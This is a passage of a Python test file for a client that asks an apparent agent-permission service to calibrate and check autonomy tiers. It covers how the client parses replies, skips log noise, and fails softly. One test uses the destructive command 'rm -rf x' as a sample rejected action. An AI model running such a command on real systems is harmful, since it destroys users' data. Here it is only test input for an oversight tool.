                                            "tier_evaluation": {"recommendation": "promote"}})
    payload = await client.calibrate(
        action_category="Bash:write", action_description="Bash: rm -rf x", outcome="rejected"
    )
    assert payload is not None
    assert payload["tier_evaluation"]["recommendation"] == "promote"
    assert payload["arguments"]["action_category"] == "Bash:write"
    assert payload["arguments"]["outcome"] == "rejected"


async def test_stdio_skips_notifications_and_log_noise(tmp_path):
    """A server notification + a non-JSON log line on stdout before the response
    must not derail the read — the client waits for the matching id."""
    client = _stdio_client(tmp_path, extra={"tier": "earned"}, noise=True)
    result = await client.autonomy_check("Read")
    assert result is not None and result["tier"] == "earned"


async def test_stdio_best_effort_on_dead_server(tmp_path):
    """Server exits immediately (EOF before any reply) → None, never raises."""
    client = _stdio_client(tmp_path, die=True)
    assert await client.autonomy_check("Bash") is None


async def test_stdio_best_effort_on_unspawnable_command(tmp_path):
    """A bad command (spawn raises) is swallowed → None, never raises."""
    client = _stdio_client(tmp_path, bad=True)
    assert await client.calibrate(
        action_category="Bash", action_description="x", outcome="approved"
    ) is None
